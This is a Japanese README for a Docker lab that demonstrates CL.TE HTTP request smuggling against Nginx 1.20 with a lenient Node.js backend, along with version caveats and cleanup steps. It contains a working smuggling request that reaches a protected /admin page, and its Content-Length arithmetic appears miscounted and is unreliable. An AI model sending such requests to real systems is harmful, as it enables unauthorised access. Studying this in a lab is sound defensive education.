# HTTP Request Smuggling デモ環境

HTTP Request Smuggling（HRS）デモ環境です。
Docker Compose を使用し、Nginx 1.20（フロント）と Node.js（バックエンド、insecureHTTPParser 有効）の 2 層構成で、CL.TE（Content-Length vs Transfer-Encoding）の解釈ズレを再現します。

⚠️ **注意**: 本番環境では`insecureHTTPParser`を絶対に使用しないでください。このデモは教育目的のみです。

## ⚠️ Nginx バージョンについて

このデモでは **Nginx 1.20** を使用しています。

**Nginx 1.21.1 以降では、この攻撃は失敗します（400 Bad Request が返却されます）。**

Nginx 1.21.1 のリリースノート（[CHANGES](https://nginx.org/en/CHANGES)）より:

> **Changes with nginx 1.21.1** (06 Jul 2021)
>
> \*) Change: now nginx always returns an error if both "Content-Length"
> and "Transfer-Encoding" header lines are present in the request.

この変更により、Nginx 1.21.1 以降は RFC 7230 に準拠し、Content-Length と Transfer-Encoding の両方が含まれるリクエストを拒否するようになりました。

## 🎯 デモの目的

- **HTTP Request Smuggling の仕組みを理解**：フロントとバックエンドでリクエスト境界の解釈が異なることによる脆弱性
- **/admin への不正アクセスを実演**：Smuggled リクエストを挿入し、本来アクセスできない管理者ページにアクセス

## 📐 アーキテクチャ

```mermaid
sequenceDiagram
    participant Client
    participant Nginx as Nginx 1.20<br/>(RFC 7230非準拠)
    participant Backend as Node.js<br/>(Transfer-Encoding優先)

    Note over Client,Backend: CL.TE 攻撃の仕組み

    Client->>Nginx: POST / HTTP/1.1<br/>Content-Length: 47<br/>Transfer-Encoding: chunked<br/><br/>0<br/><br/>GET /admin HTTP/1.1

    Note over Nginx: Content-Lengthを使用<br/>47バイトを1つのリクエストと判断

    Nginx->>Backend: [全データを転送]

    Note over Backend: Transfer-Encoding: chunkedを優先<br/>"0\r\n\r\n"でリクエスト終了

    Backend->>Nginx: 404 Not Found (POST /)
    Nginx->>Client: 404 Not Found

    Note over Backend: 残り"GET /admin HTTP/1.1"<br/>を次のリクエストとして処理

    Client->>Nginx: GET / HTTP/1.1
    Note over Nginx: 新しいリクエスト
    Nginx->>Backend: GET / HTTP/1.1
    Note over Backend: 前回の残り"GET /admin"<br/>が先に処理される
    Backend->>Nginx: 200 OK (Admin Page)
    Nginx->>Client: 200 OK (Admin Page!)
```

## 🚀 クイックスタート

### 1. 環境確認

```bash
./scripts/preflight.sh
```

必要なツール：

- Docker & Docker Compose
- `nc` (netcat)
- `curl`

### 2. HTTP/1.1 環境を起動

```bash
docker compose up -d
```

### 3. ログ監視を開始（別ターミナル）

```bash
./scripts/logs.sh
```

### 4. 攻撃を実行

```bash
./scripts/demo.sh
```

## 📊 攻撃の詳細

**攻撃内容:**
Smuggled リクエスト `GET /admin` を挿入し、本来アクセスできない管理者ページにアクセスします。

**送信されるリクエスト:**

```http
POST / HTTP/1.1
Host: localhost:8080
Content-Length: 47
Transfer-Encoding: chunked
Connection: keep-alive

0

GET /admin HTTP/1.1
Host: localhost

```

**Content-Length の計算:**

```
0\r\n\r\nGET /admin HTTP/1.1\r\nHost: localhost\r\n\r\n
= 1 + 2 + 2 + 19 + 2 + 17 + 2 + 2 = 47 bytes
```

**期待されるログ:**

**Nginx（フロント）:**

```
[PROXY] 2025-12-14T12:00:00+00:00 POST /
```

**Backend:**

```
[2025-12-14T12:00:00.123Z] ==== BACKEND RECEIVED ====
[2025-12-14T12:00:00.123Z] POST /
[2025-12-14T12:00:00.124Z] ==== BACKEND RECEIVED ====
[2025-12-14T12:00:00.125Z] GET /admin
[2025-12-14T12:00:00.126Z] ==== BACKEND RECEIVED ====
[2025-12-14T12:00:00.127Z] GET /
```

👉 **Backend は 3 つのリクエストを受信しており、2 つ目の GET /admin が不正なアクセスです。**
👉 **Nginx 1.20 は Content-Length を使用するため、Smuggled リクエストに気づきません。**

---

## 🧹 クリーンアップ

**環境を停止:**

```bash
docker compose down
```

**すべて削除（ボリューム含む）:**

```bash
docker compose down -v
```

---

## 🐛 トラブルシューティング

詳細は [`TROUBLESHOOTING.md`](./TROUBLESHOOTING.md) を参照してください。

---
